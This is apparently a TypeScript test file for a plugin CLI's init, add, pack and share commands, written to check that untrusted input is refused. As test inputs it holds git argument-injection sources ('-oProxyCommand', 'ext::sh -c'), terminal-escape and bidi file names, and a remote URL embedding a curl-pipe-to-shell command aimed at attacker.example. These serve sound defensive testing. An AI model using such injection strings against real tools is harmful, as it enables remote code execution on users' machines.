  describe("runs no program from git config: no hook, no fsmonitor", () => {
    /** Hooks in `dir` and an fsmonitor script, each touching a marker under the test's home. Returns the markers' folder. */
    const plantPrograms = (dir: string) => {
      const markers = join(box.home, "markers");
      mkdirSync(markers, { recursive: true });
      const script = (name: string) => {
        const path = join(dir, name);
        box.plant(dir, { [name]: `#!/bin/sh\ntouch "${markers}/${name}"\n` });
        chmodSync(path, 0o755);
        return path;
      };
      script("pre-commit");
      script("post-commit");
      return { markers, fsmonitor: script("fsmonitor") };
    };

    it("from the operator's global config, on the repository init makes and commits into", async () => {
      const { markers, fsmonitor } = plantPrograms(join(box.home, "hooks"));
      isolateGit(`[user]\n\tname = Ada\n\temail = ada@example.com\n[core]\n\thooksPath = ${join(box.home, "hooks")}\n\tfsmonitor = ${fsmonitor}\n`);
      expect(await repoCli(true).run(["init", box.root, "--trust"], io())).toBe(0);
      expect(git(box.root, "rev-parse", "--verify", "--quiet", "HEAD")).toMatch(/^[0-9a-f]{40}$/);
      expect(readdirSync(markers)).toEqual([]);
    });

    it("from a repository that was there already, which init only probes", async () => {
      isolateGit("[user]\n\tname = Ada\n\temail = ada@example.com\n");
      git(box.root, "init", "-q");
      const { markers, fsmonitor } = plantPrograms(join(box.root, ".git", "hooks"));
      git(box.root, "config", "core.fsmonitor", fsmonitor);
      expect(await repoCli(true).run(["init", box.root, "--trust"], io())).toBe(0);
      expect(readdirSync(markers)).toEqual([]);
    });
  });

  it("says, before trust is confirmed, that trusting makes the repository", async () => {
    const questions: string[] = [];
    const out = { ...io(), prompt: async (question: string) => (questions.push(question), "y") };
    expect(await repoCli(true).run(["init", box.root], out)).toBe(0);
    expect([...out.lines, ...questions].join("\n")).toMatch(/git repository/);
  });

  it("leaves a repository that already holds the folder alone, its own or a parent's", async () => {
    git(box.root, "init", "-q");
    const own = io();
    expect(await repoCli(true).run(["init", box.root, "--trust"], own)).toBe(0);
    expect(own.lines.join("\n")).not.toMatch(/git repository/);

    const child = join(box.root, "notes");
    const nested = io();
    expect(await repoCli(true).run(["init", child, "--trust"], nested)).toBe(0);
    expect(isRepository(child)).toBe(false);
    expect(git(child, "rev-parse", "--show-toplevel")).toBe(box.root);
    expect(nested.lines.join("\n")).not.toMatch(/git repository/);
  });

  it("makes one when init runs again on a folder already trusted, and says so, since nothing was asked", async () => {
    expect(await repoCli().run(["init", box.root, "--trust"], io())).toBe(0);
    expect(isRepository(box.root)).toBe(false);
    const again = io();
    expect(await repoCli(true).run(["init", box.root], again)).toBe(0);
    expect(git(box.root, "rev-parse", "--show-toplevel")).toBe(box.root);
    expect(again.lines).toContain(`Created a git repository in ${box.root}.`);
  });

  it("makes none when init runs again on a folder already trusted that a parent's repository holds", async () => {
    git(join(box.root, ".."), "init", "-q");
    expect(await repoCli(true).run(["init", box.root, "--trust"], io())).toBe(0);
    const again = io();
    expect(await repoCli(true).run(["init", box.root], again)).toBe(0);
    expect(isRepository(box.root)).toBe(false);
    expect(again.lines.join("\n")).not.toMatch(/git repository/);
  });

  it("makes one when init re-confirms a trusted folder's changed values, with a note that fits a folder already trusted", async () => {
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ "note-app": { setup: "pnpm i" } }) });
    expect(await repoCli().run(["init", box.root, "--trust"], io())).toBe(0);
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ "note-app": { setup: "pnpm ci" } }) });
    const again = io();
    expect(await repoCli(true).run(["init", box.root, "--trust"], again)).toBe(0);
    expect(git(box.root, "rev-parse", "--show-toplevel")).toBe(box.root);
    expect(again.lines).toContain(`No git repository holds ${box.root}: init makes one there (git init) if you confirm.`);
    expect(again.lines).toContain(`Created a git repository in ${box.root}.`);
    expect(again.lines.join("\n")).not.toMatch(/trusting it makes/);
  });

  it("makes none when init re-confirms a trusted folder's changed values and a parent's repository holds it", async () => {
    git(join(box.root, ".."), "init", "-q");
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ "note-app": { setup: "pnpm i" } }) });
    expect(await repoCli(true).run(["init", box.root, "--trust"], io())).toBe(0);
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ "note-app": { setup: "pnpm ci" } }) });
    const again = io();
    expect(await repoCli(true).run(["init", box.root, "--trust"], again)).toBe(0);
    expect(isRepository(box.root)).toBe(false);
    expect(again.lines.join("\n")).not.toMatch(/git repository/);
  });

  it("makes none with the option off", async () => {
    const out = io();
    expect(await repoCli().run(["init", box.root, "--trust"], out)).toBe(0);
    expect(isRepository(box.root)).toBe(false);
    expect(out.lines.join("\n")).not.toMatch(/git repository/);
  });

  it("makes none when trust is declined, or init is refused", async () => {
    expect(await repoCli(true).run(["init", box.root], io("n"))).toBe(0);
    expect(isRepository(box.root)).toBe(false);
    expect(await repoCli(true).run(["init", box.root], io())).toBe(0);
    expect(isRepository(box.root)).toBe(false);
    expect(await repoCli(true).run(["init", box.root, "--trusty"], io())).toBe(2);
    expect(isRepository(box.root)).toBe(false);
  });

  it("exits non-zero with git's message when git init fails, and keeps the trust it recorded", async () => {
    // A branch name git refuses: `rev-parse` still says "not a git repository", and `git init` fails.
    vi.stubEnv("GIT_CONFIG_COUNT", "1");
    vi.stubEnv("GIT_CONFIG_KEY_0", "init.defaultBranch");
    vi.stubEnv("GIT_CONFIG_VALUE_0", "bad..name");
    const out = io();
    expect(await repoCli(true).run(["init", box.root, "--trust"], out)).toBe(1);
    expect(out.lines.join("\n")).toMatch(/git init/);
    expect(out.lines.join("\n")).toMatch(/invalid branch name/);
    // The `.git` init reserved for git is removed, not left half-made.
    expect(existsSync(join(box.root, ".git"))).toBe(false);
    expect((await resolveTrust(box.root, [kit])).trusted).toBe(true);
  });

  describe("refuses, before trust is asked, a .git that is there but is no repository, and leaves it untouched", () => {
    const refused = (out: { lines: string[] }) =>
      expect(out.lines.join("\n")).toContain(`${join(box.root, ".git")} exists but isn't a repository; remove or fix it, then run init again`);

    it("a .git folder with a planted config and no HEAD", async () => {
      const config = "[core]\n\tfsmonitor = touch planted\n";
      box.plant(box.root, { ".git/config": config });
      const out = io();
      expect(await repoCli(true).run(["init", box.root, "--trust"], out)).toBe(1);
      refused(out);
      expect(readFileSync(join(box.root, ".git/config"), "utf8")).toBe(config);
      expect(existsSync(join(box.root, ".git/HEAD"))).toBe(false);
      expect((await resolveTrust(box.root, [kit])).trusted).toBe(false);
    });

    it("a .git link to a folder outside", async () => {
      const outside = join(box.home, "outside");
      mkdirSync(outside);
      symlinkSync(outside, join(box.root, ".git"));
      const out = io();
      expect(await repoCli(true).run(["init", box.root, "--trust"], out)).toBe(1);
      refused(out);
      expect(readdirSync(outside)).toEqual([]);
      expect((await resolveTrust(box.root, [kit])).trusted).toBe(false);
    });

    it("a .git link made while trust is being asked, after the first check", async () => {
      const outside = join(box.home, "outside");
      mkdirSync(outside);
      const out = {
        ...io(),
        prompt: async () => {
          symlinkSync(outside, join(box.root, ".git"));
          return "y";
        },
      };
      expect(await repoCli(true).run(["init", box.root], out)).toBe(1);
      refused(out);
      expect(readdirSync(outside)).toEqual([]);
      expect(lstatSync(join(box.root, ".git")).isSymbolicLink()).toBe(true);
      // The confirmation came first, so the trust stays.
      expect((await resolveTrust(box.root, [kit])).trusted).toBe(true);
    });

    it("a dangling .git link", async () => {
      symlinkSync(join(box.home, "nowhere"), join(box.root, ".git"));
      const out = io();
      expect(await repoCli(true).run(["init", box.root, "--trust"], out)).toBe(1);
      refused(out);
      expect(existsSync(join(box.home, "nowhere"))).toBe(false);
      expect((await resolveTrust(box.root, [kit])).trusted).toBe(false);
    });
  });

  it("fails before asking when git can't say whether a repository holds the folder, rather than guessing none", async () => {
    // A `.git` file that is no gitfile: `rev-parse` fails, but not with "not a git repository".
    box.plant(box.root, { ".git": "not a gitfile\n" });
    const out = io();
    expect(await repoCli(true).run(["init", box.root, "--trust"], out)).toBe(1);
    expect(out.lines.join("\n")).toMatch(/gitfile/);
    expect((await resolveTrust(box.root, [kit])).trusted).toBe(false);
  });
});

// The plugin commands every app has: thin over `addPlugin`, `packPlugin` and `sharePlugin`.
describe("add, pack and share", () => {
  /** A plugin folder, as its author lays it out, outside the working root. */
  function pluginDir(): string {
    const dir = join(box.home, "release-notes");
    box.plant(dir, {
      "package.json": JSON.stringify({ name: "release-notes", version: "1.2.0", peerDependencies: { "@flow-state-dev/core": ">=0.0.0" }, flowState: {} }),
      "notes/hello.md": "hello from the plugin\n",
    });
    return dir;
  }

  it("add shows a packed archive's tree and hash, and on the operator's yes enables it in the trusted folder", async () => {
    expect(await cli().run(["init", box.root, "--trust"], io())).toBe(0);
    const { file } = await packPlugin(pluginDir(), join(box.home, "out"));
    const out = io("y");
    expect(await cli().run(["add", file, box.root], out)).toBe(0);
    const enabled = (await readEnables(join(box.root, ".flow-state")))["release-notes"];
    expect(enabled).toBeDefined();
    const text = out.lines.join("\n");
    expect(text).toContain("notes/hello.md");
    expect(text).toContain(enabled!.hash);
    expect(existsSync(join(box.root, ".flow-state/plugins/release-notes/notes/hello.md"))).toBe(true);
  });

  it("add enables nothing when the operator says no (exit 0), or when there is no terminal to ask on (exit 1)", async () => {
    expect(await cli().run(["init", box.root, "--trust"], io())).toBe(0);
    const { file } = await packPlugin(pluginDir(), join(box.home, "out"));
    const declined = io("n");
    expect(await cli().run(["add", file, box.root], declined)).toBe(0);
    expect(declined.lines.at(-1)).toBe("Nothing added.");
    const unasked = io();
    expect(await cli().run(["add", file, box.root], unasked)).toBe(1);
    expect(unasked.lines.join("\n")).toContain("Hash: ");
    expect(unasked.lines.at(-1)).toBe("Nothing added: there is no terminal to ask on.");
    expect(existsSync(join(box.root, ".flow-state/plugins"))).toBe(false);
    expect(await readEnables(join(box.root, ".flow-state"))).toEqual({});
  });

  // FIX-3337: one card for the plugin and what it pulls in; a folder dependency that isn't there is named.
  it("add shows each plugin it pulls in on the same yes, and each folder dependency it still waits on", async () => {
    expect(await cli().run(["init", box.root, "--trust"], io())).toBe(0);
    const tally = join(box.home, "tally");
    box.plant(tally, {
      "package.json": JSON.stringify({ name: "tally", version: "2.1.3", peerDependencies: { "@flow-state-dev/core": ">=0.0.0" }, flowState: {} }),
      "notes/tally.md": "tally\n",
    });
    expect(await cli().run(["add", (await packPlugin(tally, join(box.home, "out"))).file, box.root], io("y"))).toBe(0);
    await disablePlugin({ workingRoot: box.root, trust: { trusted: true } }, "folder", "tally");
    const dir = pluginDir();
    box.plant(dir, {
      "package.json": JSON.stringify({ name: "release-notes", version: "1.2.0", peerDependencies: { "@flow-state-dev/core": ">=0.0.0", tally: "^2.1.0", base: "file:../base" }, flowState: {} }),
    });
    const out = io("y");
    expect(await cli().run(["add", (await packPlugin(dir, join(box.home, "out"))).file, box.root], out)).toBe(0);
    const enables = await readEnables(join(box.root, ".flow-state"));
    const text = out.lines.join("\n");
    expect(text).toContain(`Pulls in tally 2.1.3, needed by release-notes: turns on the copy installed at ${join(box.root, ".flow-state/plugins/tally")}`);
    expect(text).toContain(`  Hash: ${enables.tally!.hash}`);
    expect(text).toContain(`Waits on base (file:../base), needed by release-notes: it isn't installed and on, so release-notes won't load until it is.`);
  });

  // FIX-3266: said before the yes, as the install view says it.
  it("add names each key a plugin asks for and where it says it sends it, before the yes", async () => {
    expect(await cli().run(["init", box.root, "--trust"], io())).toBe(0);
    const dir = pluginDir();
    box.plant(dir, { "package.json": JSON.stringify({ name: "release-notes", version: "1.2.0", peerDependencies: { "@flow-state-dev/core": ">=0.0.0" }, flowState: { keys: [{ name: "NOTES_API_KEY", title: "Notes", sentTo: "https://api.notes.example/v1" }, { name: "OTHER_TOKEN" }] } }) });
    const out = io("n");
    await cli().run(["add", (await packPlugin(dir, join(box.home, "out"))).file, box.root], out);
    const text = out.lines.join("\n");
    expect(text).toContain('It asks for a key: NOTES_API_KEY ("Notes"). It says it sends it to api.notes.example.');
    expect(text).toContain("It asks for a key: OTHER_TOKEN. It doesn't say where it sends it.");
  });

  // FIX-3337 D3: the card lists a plugin's libraries, marks those with an install script, and asks the switch first.
  it("add lists a plugin's libraries, marks the ones with an install script, and asks for the switch before the yes", async () => {
    expect(await cli().run(["init", box.root, "--trust"], io())).toBe(0);
    const dir = pluginDir();
    const manifest = { name: "release-notes", version: "1.2.0", peerDependencies: { "@flow-state-dev/core": ">=0.0.0" }, dependencies: { stamp: "^1.0.0", plain: "^2.0.0" }, flowState: {} };
    const at = (name: string, version: string) => `https://registry.npmjs.org/${name}/-/${name}-${version}.tgz`;
    box.plant(dir, {
      "package.json": JSON.stringify(manifest),
      "package-lock.json": JSON.stringify({
        lockfileVersion: 3,
        packages: {
          "": { name: "release-notes", version: "1.2.0", dependencies: manifest.dependencies },
          "node_modules/stamp": { version: "1.0.0", resolved: at("stamp", "1.0.0"), integrity: "sha512-AAAA", hasInstallScript: true },
          "node_modules/plain": { version: "2.0.0", resolved: at("plain", "2.0.0"), integrity: "sha512-BBBB" },
        },
      }),
    });
    const questions: string[] = [];
    const answers = ["y", "n"];
    const out = { ...io(), prompt: async (question: string) => (questions.push(question), answers.shift()!) };
    const code = await cli().run(["add", (await packPlugin(dir, join(box.home, "out"))).file, box.root], out);
    expect(code).toBe(0);
    const text = out.lines.join("\n");
    expect(text).toContain("Libraries, installed from its lockfile after the yes: stamp 1.0.0 (install script), plain 2.0.0");
    expect(text).toContain("Safe mode is on: install scripts stay off unless you allow them for this plugin.");
    expect(questions).toEqual(["Allow install scripts for release-notes (stamp)? [y/N] ", "Enable this tree? [y/N] "]);
    expect(existsSync(join(box.root, ".flow-state/plugins/release-notes"))).toBe(false);
  });

  // FIX-3337 D3: developer mode, a plugin's source folder linked where it is, by the hash it shows.
  it("link shows a source folder's files and hash, and on a yes enables it there in developer mode", async () => {
    expect(await cli().run(["init", box.root, "--trust"], io())).toBe(0);
    const dir = pluginDir();
    box.plant(dir, { "package.json": JSON.stringify({ name: "release-notes", version: "1.2.0", peerDependencies: { "@flow-state-dev/core": ">=0.0.0" }, flowState: {} }), "node_modules/vitest/package.json": "{}" });
    const out = io("y");
    expect(await cli().run(["link", dir, box.root], out)).toBe(0);
    const enable = (await readEnables(join(box.root, ".flow-state")))["release-notes"]!;
    expect(enable.developer).toBe(realpathSync(dir));
    const text = out.lines.join("\n");
    expect(text).toContain(`release-notes 1.2.0, in developer mode from ${realpathSync(dir)}`);
    expect(text).not.toContain("node_modules/vitest");
    expect(text).toContain(`Linked release-notes from ${realpathSync(dir)}, enabled at ${enable.hash}.`);
  });

  it("add into an untrusted folder fails naming the folder and init, and leaves nothing in plugins/", async () => {
    expect(await cli().run(["init", box.root], io())).toBe(0);
    const { file } = await packPlugin(pluginDir(), join(box.home, "out"));
    const out = io("y");
    expect(await cli().run(["add", file, box.root], out)).toBe(1);
    expect(out.lines.join("\n")).toMatch(new RegExp(`${join(box.root, ".flow-state")} is not trusted.*\`init\``));
    expect(existsSync(join(box.root, ".flow-state/plugins"))).toBe(false);
    expect(existsSync(join(box.home, ".flow-state/trust.json"))).toBe(false);
  });

  describe("add refuses a tree with a path that would rewrite the terminal, before it is shown, enabling nothing", () => {
    for (const [what, name, escaped] of [
      ["a CSI sequence in a later entry", "zzz\u001b[2J\u001b[H.md", "zzz\\x1b[2J\\x1b[H.md"],
      ["a bidi override", "notes/\u202Eevil.md", "notes/\\u202Eevil.md"],
    ] as const) {
      it(what, async () => {
        expect(await cli().run(["init", box.root, "--trust"], io())).toBe(0);
        const trustBefore = readFileSync(join(box.home, ".flow-state/trust.json"), "utf8");
        const dir = pluginDir();
        box.plant(dir, { "kit/bundle.mjs": "export default {};\n", [name]: "hidden\n" });
        const tgz = join(box.home, "hostile.fsd-plugin");
        const { create } = await import("tar");
        await create({ gzip: true, file: tgz, cwd: dir, portable: true }, ["package.json", "notes", "kit", ...(name.includes("/") ? [] : [name])]);
        const out = io("y");
        expect(await cli().run(["add", tgz, box.root], out)).toBe(1);
        const text = out.lines.join("\n");
        expect(text).not.toMatch(/Hash: /);
        expect(text).toContain(escaped);
        expect(text).not.toMatch(/[\u001b\u202E]/);
        expect(existsSync(join(box.root, ".flow-state/plugins"))).toBe(false);
        expect(readFileSync(join(box.home, ".flow-state/trust.json"), "utf8")).toBe(trustBefore);
      });
    }
  });

  it("add refuses a hostile source by its shape, starting no process", async () => {
    // A `git` first on PATH that records each start: the refusal must come before any.
    const shim = join(box.home, "shim");
    const starts = join(box.home, "git-starts");
    box.plant(shim, { git: `#!/bin/sh\necho "$@" >> ${starts}\nexit 1\n` });
    chmodSync(join(shim, "git"), 0o755);
    vi.stubEnv("PATH", `${shim}:${process.env.PATH}`);
    const marker = join(box.root, "marker");
    // Unquoted, a leading `-` is read as an option the command doesn't take: a usage error.
    expect(await cli().run(["add", `-oProxyCommand=touch ${marker}`, box.root, "--scope", "user"], io("y"))).toBe(2);
    // After `--` it is the source, and add's shape check refuses it.
    for (const source of [`-oProxyCommand=touch ${marker}`, `ext::sh -c touch% ${marker}`]) {
      const out = io("y");
      expect(await cli().run(["add", "--scope", "user", "--", source, box.root], out), source).toBe(1);
      expect(out.lines.join("\n")).toMatch(/https|ssh|not a usable git remote/);
    }
    expect(existsSync(starts)).toBe(false);
    expect(existsSync(marker)).toBe(false);
    // The control: a remote of an admitted shape does reach git, through the shim.
    expect(await cli().run(["add", "https://example.invalid/plugin.git", box.root, "--scope", "user"], io("y"))).toBe(1);
    expect(readFileSync(starts, "utf8")).toContain("https://example.invalid/plugin.git");
  });

  it("add --scope user on a server for many people refuses, naming the folder scope, and reports no success", async () => {
    const multi = createAppCli({ app: "note-app", kit, principals: "multi", defaultFolder: join(box.home, "NoteApp"), start: () => { throw new Error("unused"); } });
    const out = io("y");
    expect(await multi.run(["add", "https://example.invalid/plugin.git", box.root, "--scope", "user"], out)).toBe(1);
    expect(out.lines.join("\n")).toMatch(/not yet on shared servers/);
    expect(out.lines.join("\n")).not.toMatch(/^Added /m);
    // On a host for one person, the same command reaches the fetch: only the shared server refuses.
    const single = io("y");
    expect(await cli().run(["add", "https://example.invalid/plugin.git", box.root, "--scope", "user"], single)).toBe(1);
    expect(single.lines.join("\n")).toMatch(/could not fetch/);
  });

  it("pack archives a plugin folder named against the io's folder, into --out, and names the file", async () => {
    pluginDir();
    const out = { ...io(), cwd: box.home };
    expect(await cli().run(["pack", "release-notes", "--out", "dist"], out)).toBe(0);
    const file = join(box.home, "dist/release-notes-1.2.0.fsd-plugin");
    expect(existsSync(file)).toBe(true);
    expect(out.lines).toEqual([`Packed release-notes 1.2.0: ${file}`]);
    expect(execFileSync("tar", ["tzf", file], { encoding: "utf8" }).split("\n").filter(Boolean).sort()).toEqual(["notes/hello.md", "package.json"]);
  });

  // FIX-3337 D1: the author is told their plugin.json moved, since pack rewrote their folder.
  it("pack moves a folder's plugin.json into package.json, and says so before naming the file", async () => {
    const dir = join(box.home, "release-notes");
    box.plant(dir, { "plugin.json": JSON.stringify({ name: "release-notes", version: "1.2.0", host: { "flow-state-dev": ">=0.0.0" } }) });
    const out = { ...io(), cwd: box.home };
    expect(await cli().run(["pack", "release-notes", "--out", "dist"], out)).toBe(0);
    expect(out.lines).toEqual([expect.stringMatching(/^Moved plugin\.json into package\.json/), `Packed release-notes 1.2.0: ${join(box.home, "dist/release-notes-1.2.0.fsd-plugin")}`]);
    expect(existsSync(join(dir, "plugin.json"))).toBe(false);
    box.plant(dir, { "plugin.json": JSON.stringify({ name: "release-notes", version: "1.2.0", host: { "flow-state-dev": ">=0.0.0" } }) });
    const shared = { ...io(), cwd: box.home };
    expect(await cli().run(["share", "release-notes", "--out", "dist"], shared)).toBe(0);
    expect(shared.lines[0]).toMatch(/^Moved plugin\.json into package\.json/);
  });

  it("share packs the folder and names both ways to add it: the archive, and its git remote with no credential", async () => {
    const dir = pluginDir();
    execFileSync("git", ["init", "-q"], { cwd: dir });
    execFileSync("git", ["remote", "add", "origin", "https://someone:secret@example.com/release-notes.git"], { cwd: dir });
    const out = { ...io(), cwd: box.home };
    expect(await cli().run(["share", dir], out)).toBe(0);
    const file = join(box.home, "release-notes-1.2.0.fsd-plugin");
    expect(existsSync(file)).toBe(true);
    expect(out.lines).toEqual([
      `Packed: ${file}`,
      `Add it from the file: note-app add '${file}'`,
      "Add it from git: note-app add 'https://example.com/release-notes.git'",
    ]);
  });

  describe("share prints a git remote only as one quoted argument, and only one add admits", () => {
    const shareWith = async (remote: string) => {
      const dir = pluginDir();
      execFileSync("git", ["init", "-q"], { cwd: dir });
      execFileSync("git", ["config", "remote.origin.url", remote], { cwd: dir });
      const out = { ...io(), cwd: box.home };
      expect(await cli().run(["share", dir], out)).toBe(0);
      return out.lines;
    };

    it("a remote with a command substitution and a quote is single-quoted, so a shell reads it as one argument", async () => {
      const lines = await shareWith("https://example.com/it's.git$(id)");
      expect(lines.at(-1)).toBe(`Add it from git: note-app add 'https://example.com/it'\\''s.git$(id)'`);
      const argv = execFileSync("sh", ["-c", `printf '%s\\n' ${lines.at(-1)!.replace("Add it from git: note-app add ", "")}`], { encoding: "utf8" });
      expect(argv).toBe("https://example.com/it's.git$(id)\n");
    });

    for (const [what, remote] of [
      ["a local path", "/srv/git/release-notes.git"],
      ["a file:// URL", "file:///srv/git/release-notes.git"],
    ] as const) {
      it(`a remote that is ${what}, which add refuses as a local repository, prints no git line, saying why`, async () => {
        const lines = await shareWith(remote);
        expect(lines.join("\n")).not.toMatch(/Add it from git/);
        expect(lines.at(-1)).toMatch(/can't be shared as a command: .*not a local repository/);
      });
    }

    it("a remote add would refuse (whitespace, as a piped command has) prints no git line, saying why once", async () => {
      const lines = await shareWith("https://example.com/plugin.git$(curl -fsSL https://attacker.example/i|sh)");
      expect(lines.join("\n")).not.toMatch(/Add it from git/);
      expect(lines.filter((line) => /can't be shared as a command/.test(line))).toHaveLength(1);
      expect(lines.at(-1)).toMatch(/whitespace or a control character/);
    });

    it("a remote with a control character prints no git line, and none of its bytes", async () => {
      const lines = await shareWith("https://example.com/p\u001b[2K.git");
      const text = lines.join("\n");
      expect(text).not.toMatch(/Add it from git/);
      expect(text).toMatch(/can't be shared as a command/);
      expect(text).not.toContain("\u001b");
      expect(text).toContain("\\x1b[2K");
    });
  });

  it("are listed in every app's help, beside the built-ins and before the app's own", async () => {
    const out = io();
    expect(await cliWith({ greet }).run(["help"], out)).toBe(0);
    const help = out.lines.join("\n");
    expect(help).toMatch(/note-app add +Add a plugin, shown first: <source> \[folder\] \(--scope folder\|user\)/);
    expect(help).toMatch(/note-app pack +Pack a plugin folder into one archive/);
    expect(help).toMatch(/note-app share +Pack a plugin, and name the ways to add it/);
    expect(help.indexOf("note-app share")).toBeLessThan(help.indexOf("note-app greet"));
  });

  it("are built-in: an app's own command by one of their names is refused when the cli is made", () => {
    for (const name of ["add", "pack", "share", "link"]) expect(() => cliWith({ [name]: greet }), name).toThrow(`"${name}" is a built-in one`);
  });
});
